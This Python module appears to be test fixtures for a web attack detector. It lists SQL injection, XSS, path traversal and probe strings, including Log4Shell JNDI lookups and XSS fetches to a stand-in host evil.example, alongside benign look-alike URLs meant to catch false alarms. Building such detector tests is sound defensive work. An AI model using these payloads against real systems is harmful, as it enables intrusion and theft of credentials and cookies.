from __future__ import annotations

from urllib.parse import quote

ATTACK_PATHS = {
    "sqli": (
        "/item/1' OR '1'='1",
        "/item/1 or 1=1",
        "/item/1/**/or/**/1=1",
        "/item/-1 UNION ALL SELECT NULL,NULL,version()",
        "/user/admin'-- -",
        "/item/1 having 1=1--",
    ),
    "xss": (
        "/wiki/<script>alert(1)</script>",
        '/wiki/"><img src=x onerror=alert(1)>',
        "/wiki/<svg/onload=alert(1)>",
        "/wiki/<iframe src=//evil.example>",
    ),
    "traversal": (
        "/static/../../../../etc/passwd",
        "/cgi/..\\..\\windows\\win.ini",
        "/files/....//....//etc/shadow",
        "/app/..;/manager/status",
    ),
    "probe": (
        "/.env",
        "/api/.env.production",
        "/app/config/.env",
        "//.env",
        "/.git/config",
        "///.git/config",
        "/.git-credentials",
        "//xmlrpc.php~",
        "/index.php/\\think\\app/invokefunction",
        "/.aws/credentials",
        "/.DS_Store",
        "/phpinfo.php",
        "/phpmyadmin/index.php",
        "/cgi-bin/luci",
        "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
        "/actuator/env",
        "/backup.sql",
        "/wp-config.php.bak",
        "/${jndi:ldap://evil.example/a}",
    ),
}

ATTACK_VALUES = {
    "sqli": (
        "1' OR '1'='1",
        '" or ""="',
        "1') or ('a'='a",
        "1' UNION SELECT 1,2,3-- -",
        "1/*!50000UNION*//*!50000SELECT*/username,password from users",
        "-1 union select group_concat(table_name) from information_schema.tables",
        "admin'--",
        "admin' #",
        "1; DROP TABLE users",
        "1' AND SLEEP(5)-- -",
        "(select(0)from(select(sleep(15)))v)",
        "1';WAITFOR DELAY '0:0:5'--",
        "1'||pg_sleep(10)--",
        "1 AND (SELECT 1 FROM dual)",
        "1' ORDER BY 10-- -",
        "1' and extractvalue(1,concat(0x7e,version()))",
        "1' or true--",
        "' OR 1 -- -",
        "1 RLIKE SLEEP(5)",
        "1-SLEEP(5)",
        "1 AND ASCII(SUBSTRING((SELECT database()),1,1))>64",
    ),
    "xss": (
        "<script>alert(document.cookie)</script>",
        "<ScRiPt src=//evil.example/x.js>",
        '"><svg onload=alert(1)>',
        '" autofocus onfocus=alert(1) x="',
        "<img src=x onerror=fetch('//evil.example')>",
        "javascript:alert(1)",
        "javascript:document.location='//evil.example'",
        "';alert(1)//",
        "<details open ontoggle=alert(1)>",
        "data:text/html,<b>x",
        '"onfocus=alert(1) autofocus="',
    ),
    "traversal": (
        "../../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "....//....//etc/passwd",
        "/etc/passwd",
        "/proc/self/environ",
        "/proc/1/environ",
        "/etc/hosts",
        "file:///etc/hostname",
        "php://filter/convert.base64-encode/resource=index.php",
        "/var/www/html/../../../etc/shadow",
    ),
    "probe": (
        "${jndi:ldap://evil.example/a}",
        "${${lower:j}ndi:rmi://evil.example/a}",
    ),
}

HARMLESS_TARGETS = (
    "/",
    "/remote.php/dav/files/alice/Documents/notes..2026.txt",
    "/remote.php/dav/files/alice/.env",
    "/remote.php/dav/files/alice/backup.tar.gz",
    "/remote.php/dav/files/alice/site/config.php.bak",
    "/remote.php/dav/files/alice/O%27Reilly%20-%20SQL%20Cookbook.pdf",
    "/remote.php/dav/files/alice/50%2525%20and%201.txt",
    "/remote.php/dav/files/alice/Rock%20%27n%27%20Roll%20or%20%27Jazz%27.mp3",
    "/remote.php/dav/calendars/alice/personal/?export",
    "/remote.php/dav/addressbooks/users/alice/contacts/d%27Arc.vcf",
    "/remote.php/webdav/Photos/IMG_0001.HEIC",
    "/index.php/apps/files/?dir=/Projects/2026&fileid=12",
    "/index.php/s/AbCdEfGhIj?path=%2Fv1..final",
    "/ocs/v2.php/apps/files_sharing/api/v1/sharees?search=o%27neil&itemType=file&page=1&perPage=200&lookup=false",
    "/.well-known/caldav",
    "/.well-known/openid-configuration",
    "/index.php?title=Union_(set_theory)&action=edit&section=2",
    "/index.php?search=%22union+square%22+or+%22times+square%22",
    "/index.php?search=select+a+colour+from+the+list",
    "/index.php?title=Special:Search&search=student+union+select+committee+report",
    "/index.php?title=Special:Search&search=%27tis+the+season+--+carols",
    "/wiki/SQL_injection",
    "/wiki/Information_schema",
    "/wiki/Drop_(liquid)",
    "/wiki/Cross-site_scripting",
    "/wiki/JavaScript:_The_Good_Parts_(book)",
    "/wiki/Rock_%27n%27_Roll",
    "/wiki/What%27s_Up,_Doc%3F",
    "/wiki/..._And_Justice_for_All",
    "/wiki/C%2B%2B",
    "/api.php?action=opensearch&search=O%27Br&format=json",
    "/realms/main/protocol/openid-connect/auth?response_type=code&client_id=web-app-nextcloud&redirect_uri=https%3A%2F%2Fcloud.example.org%2Fapps%2Foidc_login%2Foidc&scope=openid%20profile%20email&state=f3a&nonce=9c1&code_challenge=Zx-_&code_challenge_method=S256",
    "/realms/main/protocol/openid-connect/logout?post_logout_redirect_uri=https%3A%2F%2Fcloud.example.org%2F&id_token_hint=eyJh.eyJp.c2ln",
    "/apps/oidc_login/oidc?state=f3a&session_state=0b7&iss=https%3A%2F%2Fauth.example.org%2Frealms%2Fmain&code=1a.2b.3c",
    "/oauth2/callback?code=1a.2b.3c&state=9c1%3Ahttps%3A%2F%2Fapp.example.org%2Fsearch%3Fq%3D%2522a%2522%26page%3D2",
    "/oauth2/start?rd=https%3A%2F%2Fapp.example.org%2F%3Fq%3D%2527x%2527",
    "/search?q=%22it%27s%20broken%22%20%23linux%20order%3Alatest",
    "/search?q=how%20to%20select%20from%20a%20table",
    "/search?q=cats%20and%20dogs%20or%20birds",
    "/search?q=%22cats%22%20and%20%22dogs%22",
    "/search?q=a%20%3C%20b%20and%20c%20%3E%20d",
    "/search?q=python%20time.sleep(5)%20blocks",
    "/t/select-all-and-delete-from-inbox/42?page=2",
    "/alice/project/compare/main...feature/union-select",
    "/alice/project/compare/v1.0.0..v1.1.0",
    "/alice/project/src/branch/main/.env.example",
    "/alice/project/raw/branch/main/.github/CODEOWNERS",
    "/alice/project/src/branch/main/scripts/backup.sql",
    "/alice/project.git/info/refs?service=git-upload-pack",
    "/group/project/-/blob/main/.git/hooks",
    "/issues/?jql=project%20%3D%20WEB%20AND%20%22Epic%20Link%22%20%3D%20%22WEB-12%22",
    "/issues/?jql=project%20%3D%20WEB%20AND%20%22Story%20Points%22%20%3D%205",
    "/issues/?jql=project%20%3D%20%22WEB%22%20AND%20status%20%3D%20%22Open%22%20ORDER%20BY%20created%20DESC",
    "/wp-login.php?redirect_to=https%3A%2F%2Fblog.example.org%2Fwp-admin%2F&reauth=1",
    "/xmlrpc.php",
    "/?s=%22hello+world%22",
    "/wp-content/uploads/2026/12/photo.min..jpg",
    "/wp-admin/load-scripts.php?c=1&load%5Bchunk_0%5D=jquery-core,jquery-migrate&ver=6.8",
    "/_matrix/client/v3/sync?filter=0&timeout=30000&since=s72595_4483_1934",
    "/_matrix/client/v3/rooms/%21abc%3Aexample.org/messages?dir=b&limit=20&filter=%7B%22lazy_load_members%22%3Atrue%7D",
    "/_matrix/client/v3/profile/%40alice%3Aexample.org",
    "/config.json?cachebuster=1",
    "/explore?left=%7B%22datasource%22%3A%22loki%22%2C%22queries%22%3A%5B%7B%22expr%22%3A%22%7Bapplication%3D%5C%22svc-prx-openresty%5C%22%7D%20%7C%3D%20%5C%22on%5C%22%22%7D%5D%7D",
    "/api/v1/query?query=sum(rate(nginx_http_requests_total%7Bapp%3D%22web-app-x%22%7D%5B5m%5D))%20by%20(host)%20and%20up%20%3D%3D%201",
    "/matomo.php?action_name=Foo%20%22bar%22&idsite=1&rec=1&url=https%3A%2F%2Fblog.example.org%2F%3Fs%3D%2527a%2527&res=1920x1080",
    "/index.php?route=/sql&db=shop&table=users&sql_query=SELECT+%2A+FROM+%60users%60+ORDER+BY+%60id%60+DESC",
    "/cool/https%3A%2F%2Fcloud.example.org%2Findex.php%2Fapps%2Frichdocuments%2Fwopi%2Ffiles%2F12_oc%3Faccess_token%3Dabc/ws?WOPISrc=https%3A%2F%2Fcloud.example.org%2Fwopi%2Ffiles%2F12&compat=/ws",
    "/api/v1/search/videos?search=don%27t%20stop&count=15&sort=-match",
    "/api/v2/search?q=%40bob%40social.example.org&resolve=true&limit=5",
    "/pluginfile.php/34/mod_resource/content/1/lecture..final.pdf",
    "/admin/phpinfo.php",
    "/theme/yui_combo.php?3.18.1/build/a.js&3.18.1/build/b.js",
    "/?_task=mail&_action=list&_search=%22re%3A%20offer%22",
    "/projects/web/work_packages?query_props=%7B%22c%22%3A%5B%22id%22%2C%22subject%22%5D%2C%22t%22%3A%22id%3Aasc%22%7D",
    "/users?email=a%2Bb%40example.org",
)

FALSE_ALARMS = {
    "/search?q=html%20%3Cscript%3E%20tag": "xss",
    "/search?q=/etc/passwd": "traversal",
    "/search?q=%22%27%20or%201%3D1%22": "sqli",
    "/index.php?dir=../": "traversal",
}


def encoded(text: str, rounds: int) -> str:
    """Return ``text`` percent-encoded, every reserved character included.

    Args:
        text: the text as the attacker means it.
        rounds: how often it is encoded.
    """
    for _ in range(rounds):
        text = quote(text, safe="")
    return text


def attack_targets(rounds: int) -> list[tuple[str, str]]:
    """Return ``(class, request target)`` of every attack sample.

    Args:
        rounds: how often the sample is encoded.

    Returns:
        Every sample path with its leading slash kept, then every sample value
        as a query parameter.
    """
    return [
        (name, "/" + encoded(path[1:], rounds))
        for name, paths in ATTACK_PATHS.items()
        for path in paths
    ] + [
        (name, "/index.php?page=" + encoded(value, rounds))
        for name, values in ATTACK_VALUES.items()
        for value in values
    ]
